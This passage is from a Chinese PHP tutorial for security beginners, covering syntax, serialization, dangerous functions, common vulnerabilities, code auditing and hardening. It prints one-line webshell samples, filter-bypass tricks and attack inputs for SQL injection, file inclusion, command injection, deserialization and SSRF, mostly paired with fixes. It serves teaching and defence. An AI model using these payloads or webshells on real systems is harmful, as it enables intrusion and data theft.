    $lines = file("/etc/passwd");                   // 每行一个元素
    print_r($lines);

    $fp = fopen("a.txt", "r");                      // 句柄方式
    while (!feof($fp)) {
        echo fgets($fp);
    }
    fclose($fp);
```

### 15.2 写文件

```php
<?php
    file_put_contents("a.txt", "内容");              // 覆盖
    file_put_contents("a.txt", "追加", FILE_APPEND); // 追加

    $fp = fopen("a.txt", "w");
    fwrite($fp, "hello");
    fclose($fp);
```

### 15.3 其他常用

```php
<?php
    var_dump(file_exists("a.txt"));   // 是否存在
    var_dump(is_file("a.txt"));       // 是否文件
    var_dump(is_dir("."));            // 是否目录
    echo filesize("a.txt");           // 字节数
    unlink("a.txt");                  // 删除
    rename("a.txt", "b.txt");         // 重命名 / 移动
    mkdir("dir");                     // 建目录
    print_r(scandir("."));            // 列目录
    echo getcwd();                    // 当前工作目录
```

### 15.4 文件上传

HTML：

```html
<form action="upload.php" method="post" enctype="multipart/form-data">
    <input type="file" name="file">
    <button>上传</button>
</form>
```

PHP：

```php
<?php
    $f = $_FILES['file'];

    var_dump($f);
    /*
    array(5) {
      ["name"]     => "a.jpg"       原始文件名
      ["type"]     => "image/jpeg"  浏览器给的 MIME（可伪造）
      ["tmp_name"] => "/tmp/phpXxx" 临时文件路径
      ["error"]    => 0             0 表示成功
      ["size"]     => 12345         字节数
    }
    */

    // 最小可用写法（有漏洞，仅演示）
    move_uploaded_file($f['tmp_name'], "uploads/" . $f['name']);
```

![文件上传流程](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-05.png)

> **网安视角**：直接使用 `$f['name']` 拼接路径 = 三个漏洞同时存在：
> 1. **任意文件上传**：传 `shell.php` 直接拿 shell。
> 2. **目录穿越**：文件名传 `../../shell.php` 写到上级目录。
> 3. **覆盖**：文件名与他人同名可覆盖。
>
> 正确做法：白名单后缀 + `pathinfo` 取后缀 + 重命名（`md5(uniqid())`）+ 限制目录 + 禁止执行。

---

## 16. 面向对象入门

代码审计 / 反序列化必须懂类。

### 16.1 类与对象

```php
<?php
    class User {
        public $name;            // 属性
        private $pwd;            // 私有，只能类内部访问

        // 构造方法：new 的时候自动执行
        public function __construct($name, $pwd) {
            $this->name = $name;
            $this->pwd  = $pwd;
        }

        // 方法
        public function hello() {
            return "我是 " . $this->name;
        }

        // 析构方法：对象销毁时执行
        public function __destruct() {
            // echo "对象销毁";
        }
    }

    $u = new User("肥鱼", "123456");
    echo $u->hello();      // 我是 肥鱼
    echo $u->name;         // 肥鱼
    // echo $u->pwd;       // 报错：私有属性
```

### 16.2 访问控制

| 修饰符 | 本类 | 子类 | 外部 |
| --- | --- | --- | --- |
| `public` | ✔ | ✔ | ✔ |
| `protected` | ✔ | ✔ | ✘ |
| `private` | ✔ | ✘ | ✘ |

### 16.3 继承与重写

```php
<?php
    class Animal {
        public function speak() {
            return "……";
        }
    }

    class Dog extends Animal {
        public function speak() {     // 重写父类方法
            return "汪汪";
        }
    }

    $d = new Dog();
    echo $d->speak();   // 汪汪
```

### 16.4 static 静态成员

```php
<?php
    class Tools {
        public static $count = 0;

        public static function inc() {
            self::$count++;
        }
    }

    Tools::inc();
    echo Tools::$count;   // 1
```

### 16.5 魔术方法（反序列化必考）

| 方法 | 触发时机 |
| --- | --- |
| `__construct()` | `new` 创建对象时 |
| `__destruct()` | 对象被销毁 / 脚本结束时 |
| `__toString()` | 对象被当字符串使用（`echo`、拼接） |
| `__invoke()` | 对象被当函数调用 `$obj()` |
| `__call($name,$args)` | 调用不存在的方法 |
| `__callStatic()` | 调用不存在的静态方法 |
| `__get($name)` | 读不存在的属性 |
| `__set($name,$v)` | 写不存在的属性 |
| `__isset()` / `__unset()` | `isset()` / `unset()` 不存在的属性 |
| `__sleep()` / `__wakeup()` | `serialize()` / `unserialize()` |
| `__serialize()` / `__unserialize()` | PHP 7.4+ 序列化新接口 |
| `__clone()` | `clone` 对象 |
| `__debugInfo()` | `var_dump()` 时 |

### 16.6 序列化与反序列化（重点）

```php
<?php
    class User {
        public $name = "feiyu";
        private $pwd = "123";
        public $arr = [1, 2];
    }

    $s = serialize(new User);
    echo $s;
    // O:4:"User":3:{s:4:"name";s:5:"feiyu";s:3:"pwd";s:3:"123";s:3:"arr";a:2:{i:0;i:1;i:1;i:2;}}

    $o = unserialize($s);
    var_dump($o);
```

格式拆解：

![序列化格式拆解](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-06.png)

常见字母：`s` 字符串、`i` 整数、`d` 浮点、`b` 布尔、`a` 数组、`O` 对象、`N` 空、`C` 自定义（`Serializable`）。

> **网安视角**：`unserialize($_GET['data'])` 就是**反序列化漏洞入口**。攻击者构造对象链，让 `__destruct` / `__wakeup` / `__toString` 依次触发，最终执行危险操作（写文件、命令执行）。这就是 **POP 链**。防御：不用 `unserialize` 处理用户输入，改用 `json_decode`；必须用时加 `allowed_classes` 白名单。

---

## 17. 错误与异常

### 17.1 错误显示控制

```php
<?php
    error_reporting(E_ALL);   // 显示所有错误，开发时用
    ini_set('display_errors', '1');
```

> **网安视角**：`display_errors=On` 会把路径、SQL、变量值直接打到页面上，等于送信息给攻击者。生产环境必须 `Off`，并 `log_errors=On`。

### 17.2 异常

```php
<?php
    function div($a, $b) {
        if ($b == 0) {
            throw new Exception("除数不能为 0");
        }
        return $a / $b;
    }

    try {
        echo div(1, 0);
    } catch (Exception $e) {
        echo "捕获到：" . $e->getMessage();
    } finally {
        echo "无论如何都执行";
    }
```

### 17.3 自定义异常

```php
<?php
    class MyException extends Exception {}

    try {
        throw new MyException("自定义错误");
    } catch (MyException $e) {
        echo $e->getMessage();
    }
```

### 17.4 常见报错含义（新手必认）

| 报错 | 含义 |
| --- | --- |
| `syntax error, unexpected ...` | 语法错误，多半缺 `;`、括号不配对 |
| `Undefined variable` | 变量没定义（或拼错大小写） |
| `Undefined index` | 数组键不存在（常用 `??` 兜底） |
| `Call to undefined function` | 函数不存在（没装扩展 / 拼错） |
| `Allowed memory size exhausted` | 内存超限 |
| `Maximum execution time exceeded` | 执行超时 |
| `Failed to open stream` | 文件打不开（路径错 / 没权限） |
| `headers already sent` | 输出在 `setcookie` / `header` 之前 |

---

## 18. 常用内置函数速查

### 18.1 类型与判断

```php
<?php
    is_array($x); is_string($x); is_int($x); is_numeric($x);
    is_null($x); is_bool($x); is_object($x); is_callable($x);
    isset($x); empty($x);      // empty: 0、"0"、""、[]、null 都为 true
    gettype($x); settype($x, "int");
```

### 18.2 数学

```php
<?php
    abs(-3);      // 3
    ceil(1.2);    // 2
    floor(1.8);   // 1
    round(1.5);   // 2
    max(1, 5, 3); // 5
    min(1, 5, 3); // 1
    rand(1, 10);  // 随机
    mt_rand(1, 10);
    intdiv(7, 2); // 3
    pow(2, 8);    // 256
```

### 18.3 编码 / 哈希 / 编码转换

```php
<?php
    md5("x"); sha1("x"); hash("sha256", "x");
    base64_encode("abc");     // YWJj
    base64_decode("YWJj");    // abc
    urlencode("a b");         // a+b
    urldecode("a+b");         // a b
    htmlspecialchars("<a>");
    htmlentities("<a>");
    bin2hex("ab");            // 6162
    hex2bin("6162");          // ab
    chr(65); ord("A");        // "A" / 65
    json_encode(['a'=>1]);    // {"a":1}
    json_decode('{"a":1}', true); // 数组
```

### 18.4 文件与路径

```php
<?php
    basename("/a/b/c.php");   // c.php
    dirname("/a/b/c.php");    // /a/b
    pathinfo("a.php");        // ["dirname"=>".", "basename"=>"a.php", "extension"=>"php", "filename"=>"a"]
    realpath("./a.php");      // 绝对路径
    file_get_contents(); file_put_contents();
    fopen(); fwrite(); fread(); fgets(); fclose(); feof();
    file(); file_exists(); unlink(); rename(); copy(); mkdir();
    scandir(); glob("*.php"); filemtime();
```

> **网安视角**：`pathinfo($file)['extension']` 是上传白名单的常用写法，但 `pathinfo` 对 `a.php.` / `a.php%00` / `a.php/.` 等边界处理不严，历史上出过很多绕过。

### 18.5 执行相关（危险函数，见第 20 章）

```php
<?php
    system(); exec(); shell_exec(); passthru(); popen(); proc_open();
    eval(); assert(); create_function(); preg_replace("/e");
    call_user_func(); call_user_func_array(); array_map();
```

---

## 19. 正则表达式

### 19.1 基本用法

```php
<?php
    $s = "我的手机号是 13812345678";

    if (preg_match("/\d{11}/", $s)) {
        echo "匹配到了";
    }

    preg_match("/(\d{11})/", $s, $m);
    print_r($m);      // $m[0] 整体，$m[1] 第一个分组

    echo preg_replace("/\d{11}/", "***********", $s);
    print_r(preg_split("/,|\|/", "a,b|c"));
    print_r(preg_grep("/^a/", ["abc", "bcd"]));
```

### 19.2 常用元字符

| 符号 | 含义 |
| --- | --- |
| `.` | 任意字符（默认不含换行） |
| `\d` `\D` | 数字 / 非数字 |
| `\w` `\W` | 字母数字下划线 / 非 |
| `\s` `\S` | 空白 / 非空白 |
| `^` `$` | 行首 / 行尾 |
| `*` `+` `?` | 0+ / 1+ / 0或1 次 |
| `{n}` `{n,m}` | 精确次数 / 范围 |
| `[abc]` `[^abc]` | 字符集 / 排除 |
| `(...)` | 分组 |
| `\|` | 或 |
| `i` `m` `s` `u` | 忽略大小写 / 多行 / `.` 包含换行 / UTF-8 |

### 19.3 转义与模式修饰符

```php
<?php
    preg_match("/^admin$/i", "ADMIN");     // 1
    preg_match("~^a/b$~", "a/b");          // 用 ~ 当分隔符，避免转义 /
    preg_match("/./s", "\n");              // s 让 . 匹配换行
    preg_match("/^中文$/u", "中文");        // u 处理 UTF-8
```

> **网安视角**：
> - `preg_match("/flag/i", $input)` 里如果 `i` 写错或用了 `m`，可能被换行绕过。
> - 老代码 `preg_replace("/xxx/e", ...)` 的 `/e` 修饰符 = **代码执行**（PHP 7 已移除）。
> - 黑名单过滤 `preg_match("/system|exec/i")` → 用 `SyStEm`、`syste''m`、`${IFS}`、Base64 等方式绕过。

---

## 20. 网安视角：危险函数与漏洞对应表

![漏洞的本质](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-08.png)

### 20.1 命令执行类

| 函数 | 说明 |
| --- | --- |
| `system($cmd)` | 执行并输出结果 |
| `exec($cmd, $out)` | 执行，结果存数组 |
| `shell_exec($cmd)` | 执行，返回全部输出（字符串） |
| `passthru($cmd)` | 执行并输出二进制安全结果 |
| `popen($cmd, 'r')` | 打开进程管道 |
| `proc_open()` | 更底层的进程控制 |
| `` `$cmd` `` | 反引号，等价 `shell_exec` |
| `pcntl_exec()` | 需要 pcntl 扩展 |
| `dl()` / `putenv()` | 加载扩展 / 设置环境变量 |

### 20.2 代码执行类

| 函数 | 说明 |
| --- | --- |
| `eval($code)` | 直接执行 PHP 代码字符串 |
| `assert($code)` | 低版本可执行字符串 |
| `create_function($args, $code)` | 内部 eval（PHP 8 移除） |
| `preg_replace("/x/e", ...)` | `/e` 修饰符执行（PHP 7 移除） |
| `call_user_func()` / `call_user_func_array()` | 动态调用任意函数 |
| `array_map('system', [$cmd])` | 回调执行 |
| `usort($arr, $fn)` | 回调执行 |
| `include` / `require` | 包含即执行（含远程文件时等于 RCE） |

### 20.3 文件 / 信息类

| 函数 | 风险 |
| --- | --- |
| `file_get_contents` / `readfile` / `file` / `fopen` | 任意文件读取、SSRF |
| `unlink` / `rmdir` / `rename` | 任意文件删除 / 移动 |
| `copy` / `move_uploaded_file` | 任意文件写入 |
| `scandir` / `glob` / `opendir` | 目录遍历 |
| `phpinfo()` | 信息泄露（路径、配置） |
| `show_source` / `highlight_file` | 源码泄露 |
| `extract()` / `parse_str()` | 变量覆盖 |
| `unserialize()` | 反序列化 |
| `curl_exec()` / `fsockopen()` | SSRF |
| `serialize()` | 配合反序列化分析 |
| `base64_decode` + `eval` | 一句话木马常见组合 |

### 20.4 一句话木马长什么样（认得出就行）

```php
<?php @eval($_POST['cmd']); ?>              // 最常见
<?php assert($_REQUEST['c']); ?>            // 老版本
<?php $a = "sys"."tem"; $a($_GET['x']); ?>  // 拼接绕过滤
<?php $_GET['a']($_GET['b']); ?>            // 动态函数
<?php include $_GET['f']; ?>                // 包含型
```

> 反向的：审计中看到这些形状，基本可以直接判定后门；自己写代码时永远不要出现。

### 20.5 过滤绕过常见招式（了解原理即可）

| 手法 | 例子 | 适用 |
| --- | --- | --- |
| 大小写 | `SyStEm` | 黑名单不区分大小写失败 |
| 拼接 | `"sys"."tem"` | 字符串黑名单 |
| 编码 | `base64_decode("c3lzdGVt")` | 关键词过滤 |
| 空格替换 | `${IFS}`、`$IFS$9`、`<`、`%09` | 空格被过滤 |
| 变量函数 | `$f="system"; $f($c);` | 函数名过滤 |
| 数组 | `?a[]=1` 绕过 `strpos` | 类型判断不严 |
| 通配符 | `/bin/ca?`、`/???/??t` | 路径过滤 |
| 回车换行 | `%0a` 绕过 `^...$`（缺 `m`/`s` 时） | 正则不严 |

---

## 21. 常见 PHP 漏洞逐条拆解

### 21.1 SQL 注入

```php
<?php
    // 危险写法
    $id = $_GET['id'];
    $sql = "SELECT * FROM users WHERE id = $id";
    $res = mysqli_query($conn, $sql);

    // 为什么危险：传 id=1 OR 1=1 就查出所有用户
    // 再传 id=1 UNION SELECT username,password FROM users
```

正确写法（预处理）：

```php
<?php
    $stmt = $conn->prepare("SELECT * FROM users WHERE id = ?");
    $stmt->bind_param("i", $id);
    $stmt->execute();
```

判断技巧：`id=1'` 报错、`id=1 and 1=1` 正常、`id=1 and 1=2` 异常 → 大概率存在注入。

### 21.2 XSS（跨站脚本）

```php
<?php
    // 反射型：直接把参数打到页面
    echo "搜索：" . $_GET['kw'];

    // 传 kw=<script>alert(1)</script> 就执行
```

修复：

```php
<?php
    echo htmlspecialchars($_GET['kw'], ENT_QUOTES, 'UTF-8');
```

### 21.3 文件包含（LFI / RFI）

```php
<?php
    include($_GET['page'] . ".php");
    // ?page=../../../../etc/passwd%00      （老版本 %00 截断）
    // ?page=php://filter/convert.base64-encode/resource=index
    // ?page=data://text/plain,<?php phpinfo();?>
    // ?page=/var/log/apache2/access.log     （日志包含）
```

### 21.4 文件上传

```php
<?php
    // 危险：只用 MIME 判断
    if ($_FILES['f']['type'] == 'image/jpeg') {
        move_uploaded_file($_FILES['f']['tmp_name'], "up/" . $_FILES['f']['name']);
    }
    // 绕过：抓包改 Content-Type，文件名仍写 shell.php
```

正确：

```php
<?php
    $allow = ['jpg', 'png', 'gif'];
    $ext = strtolower(pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION));
    if (!in_array($ext, $allow, true)) {
        die("不允许的类型");
    }
    $new = md5(uniqid()) . "." . $ext;
    move_uploaded_file($_FILES['f']['tmp_name'], __DIR__ . "/up/" . $new);
```

### 21.5 命令执行

```php
<?php
    // 危险
    $ip = $_GET['ip'];
    system("ping -c 1 " . $ip);
    // 传 ip=127.0.0.1;whoami  或 127.0.0.1|whoami 就执行任意命令
```

修复：`escapeshellarg()` / `escapeshellcmd()`，或干脆不用 shell（`filter_var($ip, FILTER_VALIDATE_IP)`）。

### 21.6 反序列化

```php
<?php
    class File {
        public $path;
        public function __destruct() {
            unlink($this->path);      // 危险操作在魔术方法里
        }
    }

    unserialize($_GET['data']);
    // 传 data=O:4:"File":1:{s:4:"path";s:11:"/etc/passwd";}
    // → 删除任意文件
```

### 21.7 弱类型比较

```php
<?php
    // 登录校验
    if ($_POST['pwd'] == $row['pwd']) { /* 登录成功 */ }
    // 若数据库里是 md5 值且以 0e 开头，传 "0" 或任意 0e 字符串可绕过
```

修复：`hash_equals()` / `password_verify()` / `===`。

### 21.8 变量覆盖

```php
<?php
    extract($_GET);            // 用户可覆盖任意同名变量
    $isAdmin = false;
    extract($_GET);            // ?isAdmin=1 直接覆盖
    if ($isAdmin) { /* 管理员 */ }
```

### 21.9 SSRF

```php
<?php
    $url = $_GET['url'];
    echo file_get_contents($url);
    // ?url=http://127.0.0.1:6379/  探测内网
    // ?url=file:///etc/passwd       读文件
```

修复：协议白名单、禁止内网 IP、`gethostbyname` 后校验。

### 21.10 XXE（XML 外部实体）

```php
<?php
    $xml = simplexml_load_string($_POST['xml'], 'SimpleXMLElement', LIBXML_NOENT);
    // 实体可读文件、发起请求
```

修复：`libxml_disable_entity_loader(true)`（PHP 8 默认安全）。

---

## 22. 代码审计入门套路

![代码审计五步法](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-07.png)

### 22.1 五步法

1. **找入口**：全局搜 `$_GET` `$_POST` `$_REQUEST` `$_COOKIE` `$_FILES` `$_SERVER`，列出所有「用户可控数据」。
2. **追数据流**：顺着变量看它最终流到哪——`echo`（XSS）、SQL 拼接（注入）、`include`（文件包含）、`system`（命令执行）、`unserialize`（反序列化）、`file_put_contents`（写文件）。
3. **看过滤**：中间有没有 `intval` `addslashes` `preg_match` `htmlspecialchars`、白名单还是黑名单、能不能绕过。
4. **看权限**：有没有 `if (!is_admin)` 这种校验、能不能越权、有没有 `===`。
5. **构造 PoC**：本地搭环境 → 发请求 → 看回显 → 拿 shell / 读 flag。

### 22.2 审计必搜关键字

```text
输入：  $_GET  $_POST  $_REQUEST  $_COOKIE  $_FILES  $_SERVER
执行：  eval  assert  system  exec  shell_exec  passthru  popen  proc_open  `  call_user_func
包含：  include  require  include_once  require_once
文件：  file_get_contents  file_put_contents  fopen  unlink  move_uploaded_file  copy  rename
SQL：   query  mysqli_query  ->exec  ->query  拼接的 "SELECT ... $var"
序列化：serialize  unserialize  __destruct  __wakeup  __toString
加密：  md5(  ==  0e    base64_decode   解密函数
配置：  display_errors  allow_url_include  disable_functions  open_basedir
```

### 22.3 一句话判断「危不危险」

> **用户输入 → 有没有经过严格校验 → 有没有进入危险函数。**

三个环节断一个就不成漏洞。审计就是在找「三个都通」的路径。

### 22.4 推荐靶场顺序

| 阶段 | 靶场 | 练什么 |
| --- | --- | --- |
| 入门 | DVWA、sqli-labs | SQL 注入、XSS、命令执行 |
| 进阶 | upload-labs、phpMyAdmin 靶场 | 文件上传绕过 |
| 提高 | CTFHub Web、BUUCTF Web | 综合、源码审计 |
| 实战 | 代码审计项目（如 xxl-job、各类 CMS 历史漏洞） | 真实源码 |

---

## 23. php.ini 安全配置

```ini
; 关闭错误显示，只记录日志
display_errors = Off
log_errors = On
error_reporting = E_ALL & ~E_DEPRECATED

; 禁止远程包含（RFI 直接消失）
allow_url_include = Off
allow_url_fopen = Off

; 禁用危险函数
disable_functions = system,exec,shell_exec,passthru,popen,proc_open,pcntl_exec,dl,eval,assert,phpinfo

; 限制 PHP 只能访问指定目录
open_basedir = /var/www/html

; 上传临时目录
upload_tmp_dir = /tmp
upload_max_filesize = 2M

; 关闭暴露版本
expose_php = Off

; 会话安全
session.cookie_httponly = On
session.cookie_secure = On
session.use_strict_mode = On
```

> **注意**：`disable_functions` 不是万能的，历史上大量绕过（LD_PRELOAD、`putenv`、`imap_open`、`ffi`、`iconv` 等）。它只是提高门槛。

---

## 24. 新手练习题目（含答案思路）

### 题 1：变量与类型

```php
<?php
    $a = "1";
    $b = 1;
    var_dump($a == $b);
    var_dump($a === $b);
    echo $a + $b;
```

<details>
<summary>答案</summary>

`bool(true)`、`bool(false)`、`2`。`==` 松散比较先转类型；`===` 要求类型一致。

</details>

### 题 2：数组遍历

把 `['a'=>1,'b'=>2,'c'=>3]` 输出成 `a:1 b:2 c:3`。

```php
<?php
    $arr = ['a'=>1, 'b'=>2, 'c'=>3];
    $out = [];
    foreach ($arr as $k => $v) {
        $out[] = "$k:$v";
    }
    echo implode(" ", $out);
```

### 题 3：文件包含判断

```php
<?php
    $page = $_GET['page'] ?? 'home';
    include(__DIR__ . "/pages/" . $page . ".php");
```

问：这算漏洞吗？怎么打？怎么修？

<details>
<summary>答案</summary>

算。`__DIR__` 只是加了前缀，`$page` 里仍可写 `../../`；后缀 `.php` 可以用 `%00`（老版本）或 `php://filter` 之类绕过，也可以包含上传的日志/图片。
修：白名单 `$allow = ['home','about','contact']; if (!in_array($page,$allow,true)) die();`

</details>

### 题 4：写一个安全的登录校验

要求：用户名密码从 POST 来、查数据库、密码用 `password_verify`。

```php
<?php
    session_start();

    $user = $_POST['user'] ?? '';
    $pwd  = $_POST['pwd'] ?? '';

    $stmt = $conn->prepare("SELECT id, pwd_hash FROM users WHERE username = ?");
    $stmt->bind_param("s", $user);
    $stmt->execute();
    $row = $stmt->get_result()->fetch_assoc();

    if ($row && password_verify($pwd, $row['pwd_hash'])) {
        $_SESSION['uid'] = $row['id'];
        echo "登录成功";
    } else {
        echo "账号或密码错误";
    }
```

### 题 5：命令执行的修复

```php
<?php
    // 原始代码
    $ip = $_GET['ip'];
    system("ping -c 1 " . $ip);

    // 修复后
    $ip = $_GET['ip'] ?? '';
    if (!filter_var($ip, FILTER_VALIDATE_IP)) {
        die("IP 不合法");
    }
    system("ping -c 1 " . escapeshellarg($ip));
```

### 题 6：找后门

在下面代码里找出可疑处。

```php
<?php
    require "config.php";
    $a = $_POST['x'] ?? '';
    $b = "sys";
    $c = "tem";
    $d = $b . $c;
    @$d($a);
```

<details>
<summary>答案</summary>

`$b . $c` 拼成 `system`，再 `$d($a)` 动态调用 → 一句话木马变体。特征是**动态函数调用 + 字符串拼接 + `@` 抑错**。

</details>

---

## 25. 学习路线与避坑清单

### 25.1 建议路线（约 3~4 周）

| 周次 | 目标 |
| --- | --- |
| 第 1 周 | 语法 + 变量/类型/数组/流程/函数，能独立写表单处理 |
| 第 2 周 | 超全局变量、Cookie/Session、文件读写与上传，能写简单登录 |
| 第 3 周 | 面向对象、序列化、SQL/PDO 基础，看懂 ThinkPHP 的控制器 |
| 第 4 周 | 危险函数、常见漏洞、审计套路，打 DVWA + sqli-labs + upload-labs |

### 25.2 新手最常踩的坑

| 坑 | 现象 | 解决 |
| --- | --- | --- |
| 忘记分号 | `syntax error` | 补齐 `;` |
| 双引号里放数组下标 | `Array to string conversion` | 用 `{$arr['k']}` |
| `==` 当 `===` 用 | 0e / 类型绕过 | 关键判断一律 `===` |
| `isset` 认为 `"0"` 有值 | 逻辑分支跑错 | 用 `empty` / `!== ''` 明确判断 |
| 上传用原名 | 任意文件上传 | 重命名 + 白名单 |
| `display_errors=On` 上线 | 路径泄露 | 生产关闭 |
| SQL 直接拼接 | 注入 | 预处理 |
| 输出不转义 | XSS | `htmlspecialchars` |
| 引入用户可控文件 | LFI | 白名单 |
| `unserialize` 用户数据 | 反序列化 RCE | 用 JSON / `allowed_classes` |

### 25.3 学习建议

- **先跑通再理解**：每个例子都改一改、打印一下，比看十遍强。
- **学会看报错**：报错信息会告诉你文件名和行号，这是最好的老师。
- **对照靶场学**：每学一个知识点，立刻去靶场找对应关卡打一遍。
- **只看防御写法不够**：要知道漏洞怎么来，才能写对防御。
- **合法边界**：只在本地靶场、授权测试、CTF 环境里练习；未授权渗透是违法的。

---

## 26. 附录：速查表

### A. 超全局变量

| 变量 | 内容 |
| --- | --- |
| `$_GET` | URL 参数 |
| `$_POST` | 表单 POST |
| `$_REQUEST` | GET+POST+COOKIE |
| `$_COOKIE` | 客户端 Cookie |
| `$_SESSION` | 服务端会话 |
| `$_FILES` | 上传文件 |
| `$_SERVER` | 服务器信息 |
| `$_ENV` | 环境变量 |
| `$GLOBALS` | 全局变量表 |

### B. 魔术方法

| 方法 | 触发 |
| --- | --- |
| `__construct` | new |
| `__destruct` | 销毁 |
| `__toString` | 当字符串用 |
| `__invoke` | 当函数调 |
| `__call` / `__callStatic` | 调不存在方法 |
| `__get` / `__set` | 读写不存在属性 |
| `__isset` / `__unset` | isset / unset |
| `__sleep` / `__wakeup` | serialize / unserialize |
| `__serialize` / `__unserialize` | 新序列化接口 |
| `__clone` | clone |
| `__debugInfo` | var_dump |

### C. 序列化格式

| 标记 | 类型 | 例子 |
| --- | --- | --- |
| `N` | null | `N;` |
| `b` | bool | `b:1;` |
| `i` | int | `i:42;` |
| `d` | float | `d:3.14;` |
| `s` | string | `s:3:"abc";` |
| `a` | array | `a:1:{i:0;s:1:"x";}` |
| `O` | object | `O:4:"User":1:{s:4:"name";s:2:"ab";}` |
| `C` | 自定义 | `C:3:"Foo":...` |

### D. 最该背的 20 个函数

`echo` `print_r` `var_dump` `isset` `empty` `is_numeric` `intval` `strlen` `substr` `str_replace` `strpos` `implode` `explode` `in_array` `count` `array_map` `file_get_contents` `file_put_contents` `include` `header`

### E. 最该背的 10 个危险函数

`eval` `system` `exec` `shell_exec` `passthru` `assert` `preg_replace(/e)` `unserialize` `extract` `call_user_func`

### F. 一句话总结

> **PHP 的语法很松，松就是漏洞的土壤。**
> 记住三件事：用户输入永远不可信；能用白名单就别用黑名单；能用 `===` 就别用 `==`。

---

*笔记版本：v1.0 ｜ 定位：新手自学网安用 PHP 基础 ｜ 适用：PHP 7/8*